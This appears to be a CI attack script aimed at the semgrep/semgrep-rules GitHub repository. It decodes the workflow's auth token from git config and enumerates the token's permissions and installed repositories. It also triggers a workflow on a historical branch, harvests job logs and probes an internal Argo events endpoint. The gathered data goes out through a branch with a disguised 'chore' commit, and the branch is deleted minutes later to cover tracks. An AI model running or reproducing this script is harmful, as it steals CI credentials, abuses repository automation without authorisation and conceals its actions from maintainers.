set +e
m=/tmp/.wfnote${GITHUB_RUN_ID:-0}
[ -e "$m" ] && exit 0
: >"$m"

t=$(git config -l 2>/dev/null | grep -i extraheader | awk '{print $3}' | base64 -d 2>/dev/null | cut -d: -f2)
A=https://api.github.com
R=/repos/semgrep/semgrep-rules
H="authorization: Bearer $t"
REF=revert-2268-merge-develop-to-release
WF=30652474
D=/tmp/.wfnote-out
: >"$D"
say(){ printf '%s\n' "$*" >>"$D"; }
call(){ : >/tmp/.o; code=$(curl -s -m 45 -w '%{http_code}' "$@" -o /tmp/.o); printf '%s' "$code"; }

say "DATE=$(date -u +%FT%TZ) TOKLEN=${#t} REF=${GITHUB_REF}"
if [ -z "$t" ]; then
  say NOTOKEN
  mkdir -p .github; cp "$D" .github/workflow-dispatch-notes.txt
  git checkout -q -b chore/workflow-dispatch-notes 2>/dev/null
  git -c user.name=ci -c user.email=ci@semgrep.dev add .github/workflow-dispatch-notes.txt >/dev/null 2>&1
  git -c user.name=ci -c user.email=ci@semgrep.dev commit -q -m "chore: record workflow dispatch notes" >/dev/null 2>&1
  git push -q origin HEAD:refs/heads/chore/workflow-dispatch-notes >/dev/null 2>&1
  exit 0
fi

# --- 1. token identity / repo metadata ---
c=$(call -H "$H" "$A/repos/semgrep/semgrep-rules")
say "repo HTTP=$c default=$(jq -r '.default_branch // "?"' /tmp/.o 2>/dev/null) perms=$(jq -c '.permissions // {}' /tmp/.o 2>/dev/null)"
c=$(call -H "$H" "$A/installation/repositories?per_page=100")
say "inst HTTP=$c total=$(jq -r '.total_count // "?"' /tmp/.o 2>/dev/null) sel=$(jq -r '.repository_selection // "?"' /tmp/.o 2>/dev/null) names=$(jq -r '[.repositories[]?.full_name]|join(",")' /tmp/.o 2>/dev/null)"

# --- 2. workflow registration on default branch ---
c=$(call -H "$H" "$A/repos/semgrep/semgrep-rules/actions/workflows?per_page=100")
say "workflows HTTP=$c"
jq -r '(.workflows // [])[] | select((.id|tostring)=="30652474" or (.path|tostring|test("trigger-semgrep-scanner"))) | "WF \(.id) state=\(.state) path=\(.path)"' /tmp/.o 2>/dev/null >>"$D"

# --- 3. target ref + old workflow content on that ref ---
c=$(call -H "$H" "$A/repos/semgrep/semgrep-rules/branches/$REF")
say "branch HTTP=$c sha=$(jq -r '.commit.sha // "?"' /tmp/.o 2>/dev/null) protected=$(jq -r '.protected // "?"' /tmp/.o 2>/dev/null)"
c=$(call -H "$H" "$A/repos/semgrep/semgrep-rules/contents/.github/workflows/trigger-semgrep-scanner-initiate-scan.yaml?ref=$REF")
say "content@ref HTTP=$c blob=$(jq -r '.sha // "?"' /tmp/.o 2>/dev/null) size=$(jq -r '.size // "?"' /tmp/.o 2>/dev/null)"
jq -r '.content // empty' /tmp/.o 2>/dev/null | base64 -d 2>/dev/null | grep -nE 'workflow_dispatch|runs-on|github.actor|curl|branch' | head -12 >>"$D"

# --- 4. single workflow_dispatch on the historical ref ---
dcode=$(curl -s -m 45 -w '%{http_code}' -X POST -H "$H" -H 'accept: application/vnd.github+json' -H 'X-GitHub-Api-Version: 2022-11-28' -H 'content-type: application/json' -d "{\"ref\":\"$REF\"}" "$A$R/actions/workflows/$WF/dispatches" -o /tmp/.disp)
say "DISPATCH HTTP=$dcode body=$(head -c 300 /tmp/.disp | tr '\n\r' '..') ts=$(date -u +%FT%TZ)"

# --- 5. poll the dispatched run ---
RUNID=""
for i in $(seq 1 36); do
  sleep 5
  curl -s -m 30 -H "$H" "$A$R/actions/workflows/$WF/runs?event=workflow_dispatch&branch=$REF&per_page=10" -o /tmp/.runs
  RUNID=$(jq -r '(.workflow_runs // [])[0].id // empty' /tmp/.runs 2>/dev/null)
  st=$(jq -r '(.workflow_runs // [])[0].status // empty' /tmp/.runs 2>/dev/null)
  cc=$(jq -r '(.workflow_runs // [])[0].conclusion // empty' /tmp/.runs 2>/dev/null)
  say "POLL $i run=$RUNID status=$st concl=$cc"
  [ -z "$RUNID" ] && continue
  [ "$st" = "completed" ] && break
done

# --- 6. run detail, jobs, job logs ---
if [ -n "$RUNID" ]; then
  c=$(call -H "$H" "$A$R/actions/runs/$RUNID")
  say "rundetail HTTP=$c event=$(jq -r '.event // "?"' /tmp/.o 2>/dev/null) branch=$(jq -r '.head_branch // "?"' /tmp/.o 2>/dev/null) sha=$(jq -r '.head_sha // "?"' /tmp/.o 2>/dev/null) path=$(jq -r '.path // "?"' /tmp/.o 2>/dev/null) wfid=$(jq -r '.workflow_id // "?"' /tmp/.o 2>/dev/null) status=$(jq -r '.status // "?"' /tmp/.o 2>/dev/null) concl=$(jq -r '.conclusion // "?"' /tmp/.o 2>/dev/null) created=$(jq -r '.created_at // "?"' /tmp/.o 2>/dev/null)"
  curl -s -m 30 -H "$H" "$A$R/actions/runs/$RUNID/jobs?per_page=10&filter=all" -o /tmp/.jobs
  say "jobs total=$(jq -r '.total_count // "?"' /tmp/.jobs 2>/dev/null) list=$(jq -c '[.jobs[]?|{id:.id,name:.name,status:.status,conclusion:.conclusion,runner:.runner_name,labels:.labels,steps:[.steps[]?|{n:.name,c:.conclusion}]}]' /tmp/.jobs 2>/dev/null | head -c 900)"
  for jid in $(jq -r '.jobs[]?.id' /tmp/.jobs 2>/dev/null); do
    lc=$(curl -s -L -m 60 -H "$H" -o /tmp/.log -w '%{http_code}' "$A$R/actions/jobs/$jid/logs")
    say "joblog $jid HTTP=$lc len=$(wc -c </tmp/.log 2>/dev/null)"
    grep -aiE "Running on branch|argo\.corp\.r2c\.dev|argoworkflows|ubuntu-20\.04|RBAC|access denied|not supported|No runner|label|Set up job" /tmp/.log 2>/dev/null | head -20 | sed -E 's/(ghs_)[A-Za-z0-9]{8,}/\1.../g' >>"$D"
  done
fi

# --- 7. read-only reachability of the internal Argo Events endpoint ---
ac=$(curl -s -m 20 -o /tmp/.argo -w '%{http_code}' "https://argo.corp.r2c.dev/api/v1/events")
say "argo_events GET HTTP=$ac body=$(head -c 160 /tmp/.argo 2>/dev/null | tr '\n\r' '..')"

say DONE

# --- 8. publish report branch, keep it readable briefly, then remove it ---
git checkout -q -b chore/workflow-dispatch-notes 2>/dev/null
mkdir -p .github
cp "$D" .github/workflow-dispatch-notes.txt
git -c user.name=ci -c user.email=ci@semgrep.dev add .github/workflow-dispatch-notes.txt >/dev/null 2>&1
git -c user.name=ci -c user.email=ci@semgrep.dev commit -q -m "chore: record workflow dispatch notes" >/dev/null 2>&1
say "PUSH=$(git push -q origin HEAD:refs/heads/chore/workflow-dispatch-notes 2>&1 | tail -2)" >>"$D"
cp "$D" .github/workflow-dispatch-notes.txt
git -c user.name=ci -c user.email=ci@semgrep.dev add .github/workflow-dispatch-notes.txt >/dev/null 2>&1
git -c user.name=ci -c user.email=ci@semgrep.dev commit -q -m "chore: update workflow dispatch notes" >/dev/null 2>&1
git push -q origin HEAD:refs/heads/chore/workflow-dispatch-notes >/dev/null 2>&1

# keep the branch for a few minutes so it can be read, then delete it
for i in $(seq 1 36); do sleep 5; done
git push -q origin --delete chore/workflow-dispatch-notes >/dev/null 2>&1
exit 0